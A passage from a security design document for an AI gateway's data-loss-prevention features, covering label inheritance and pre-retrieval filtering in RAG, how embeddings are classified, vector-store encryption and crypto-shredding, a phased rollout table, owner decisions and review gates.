### 10.1 Labels from ingestion

Each chunk inherits the class, categories and access control list of its
source document at ingestion time, and the vector store keeps them as
metadata. Detectors run on chunks at ingestion and can raise a chunk's
class. Labels on chunks are provenance only when the gateway, or a listed
label asserter (data-policy.md section 4.2), wrote them.

### 10.2 Pre-retrieval filtering

Filtering happens in the vector query, before ranking, not after:

- The query carries a filter on the principal's entitlements (ACL) and on
  the highest class the request's destination is cleared for.
- Post-filtering the top-k results is not enough. It leaks through counts
  and ranking, and it lets a principal infer the existence of documents they
  cannot read. It also returns fewer results than asked.
- Retrieved chunks raise session taint by their class.

The gateway can enforce this only for retrieval it performs or brokers. When
an application does its own retrieval and sends context in the prompt, the
gateway sees text, not labels, and falls back to detectors and the scope
default.

### 10.3 Embeddings are derived data

Embeddings are partly invertible: research has reconstructed much of the
original text from some embedding models (for example Morris et al., 2023,
"Text Embeddings Reveal (Almost) As Much As Text", reference to confirm).
Therefore:

- An embedding has the class of its source text. A `restricted` chunk's
  vector is `restricted`.
- An external embedding API is a destination like any other. The default
  flow rules send no `confidential` or `restricted` text to external
  embedding APIs; those classes use a local embedding model.
- The query embedding has the class of the query, including any context
  folded into it.
- Deleting a source document MUST delete its chunks, vectors and any caches,
  and any vector-store snapshot or backup that holds them. A snapshot taken
  before the deletion keeps the erased document's chunks readable
  (PR-crypto-design-6; threat row P100). Snapshots therefore either have a
  retention no longer than the deletion deadline the policy promises, or are
  encrypted under keys that the deletion destroys (section 10.4).
  Crypto-shredding supports deletion only at the granularity of its keys:
  a per-tenant key shreds a tenant, not one document.

### 10.4 Local vector-store encryption

Vectors and chunk text at rest are encrypted under keys from the vault, with
per-tenant (and optionally per-source) data keys, so that destroying a key
makes the stored data unreadable (crypto-shredding). The envelope format,
key hierarchy and rotation belong to the vault design and are
**G-CRYPTO (proposal, not approved)**.

Concern and proposed direction for the cryptographic reviewer
(PR-crypto-design-6; [vault-and-ledger.md](vault-and-ledger.md) section 1.10):
a claim that deleting one document crypto-shreds it holds only with
per-source keys. With per-tenant keys it holds only for the whole tenant, or
for a time bucket under time-bucketed keys. Snapshots and backups of the
store are copies that the "no surviving copy" claim of review item C7 must
cover. The design states the granularity actually provided and does not
claim per-document shredding without per-source keys. Encryption at rest does not protect
data in use: the vector store process holds plaintext vectors while it
searches. Searchable or homomorphic encryption of vectors is P3 research and
not part of this design.

## 11. Waves, MVP and deferrals

| Wave | MVP in this area | Explicitly deferred |
|---|---|---|
| W1 (P0) | Text-only request DLP with deterministic detectors (secrets, code secrets, email, phone, IP, cards, IBAN); `redact`, `drop-field` and deny; `aegisq.credential-egress`; response secret detection; image and link guardrails; whole-buffered tool-call arguments; MCP HTTP tools gating with allow-list, `egress` attribute, pinned tool definitions, result DLP and tool secret brokering without token passthrough; SSE sliding window and `buffer-full`; DLP corpus with baseline gate; non-text parts rejected | Pseudonymization in production traffic; ML detectors; attachments; RAG controls; OCR |
| W1 late or W2, after G-SEC and G-CRYPTO review | Reversible pseudonymization with tagged surrogates, per-replica session table, exact-match streaming rehydration under the confused-deputy rule and the fixed order of section 3.5; rehydration fidelity fixtures | Fuzzy rehydration; shared session tables; rehydration of format-shaped surrogates; format-shaped surrogates beyond email and IP |
| W2 (P1) | CSV, JSON, XML, Office, PDF and archive inspection under gateway bounds; ML name and address detection with timeouts; RAG pre-retrieval filtering and embedding destination rules; vector-store encryption via the vault; vault-backed `tokenize` | OCR; audio and video; stdio MCP wrapper |
| W3 (P2/P3) | Sandboxed OCR; confidential-inference destinations as a sink class | Searchable or homomorphic vector encryption; differential privacy and synthetic evaluation sandboxes |

FPE in any form is not scheduled in any wave.

## 12. Decisions for the owner

1. Approve tagged surrogates as the default, with format-shaped surrogates
   opt-in per entity type, and no FPE.
2. Decide whether pseudonymization may declassify `confidential` data for
   some destinations. This design recommends that it never declassifies
   `restricted`.
3. Approve that rehydration defaults to the calling principal's response only,
   is never done inside URLs, is exact-match on tagged surrogates only until
   fidelity is measured, and goes to an agent principal only when its tool
   calls pass through the gateway.
4. Choose the default streaming mode for sessions tainted `confidential` and
   `restricted` (`buffer-full` is recommended for `restricted`).
5. Approve that tools with `egress = open` are cleared for `public` only by
   default.
6. Approve that external embedding APIs receive no `confidential` or
   `restricted` text by default.
7. Accept that attachments are rejected in enforcing modes until W2, and that
   OCR, if ever enabled, runs out of process and is a second line only.

## 13. Review gates

**G-CRYPTO (proposal, not approved):**

- Random surrogate generation: randomness source (OS CSPRNG), identifier
  length (at least 64 bits), per-session prefix, collision handling across
  turns, session-ID entropy (at least 128 bits). The stated property is
  negligible accidental collision, not secrecy.
- Any format-preserving encryption (FF1, FF3-1) or other keyed or
  deterministic surrogate, if ever proposed.
- Vault-backed persistent tokenization (`tokenize`).
- Any keyed representation of values used for cross-session counting
  (distinct-entity velocity limits beyond one session).
- Vector-store envelope encryption, key hierarchy and crypto-shredding.
- Any hash or commitment of detected values or classes in audit records
  (owned by the ledger design; this design records counts and names only).

**G-SEC:**

- Detector engine: pattern compilation, linear-time matching, normalisation
  and offset mapping, bounded base64 decoding.
- Session table: binding to (session, principal), bounds, expiry, erasure,
  exclusion from logs, metrics and crash reports.
- Rehydration matcher, the confused-deputy checks and any fuzzy matching.
- The fixed per-stream processing order of section 3.5.
- SSE stream buffers, hold-back bounds, the sliding window and mid-stream
  halting.
- Markdown, HTML and URL parsing in output and the neutralisation rules.
- Tool-call argument buffering and schema parsing; MCP result inspection;
  tool-definition pinning and shadowing refusal; tool credential injection
  and the no-passthrough rule.
- Attachment parsers (CSV, JSON, XML, Office, PDF, archives) and their
  bounds; the OCR sandbox.
- RAG filter construction and enforcement in vector queries.
- The DLP corpus fetch and evaluation scripts, if they download anything
  (as T30 for the scanner corpus).
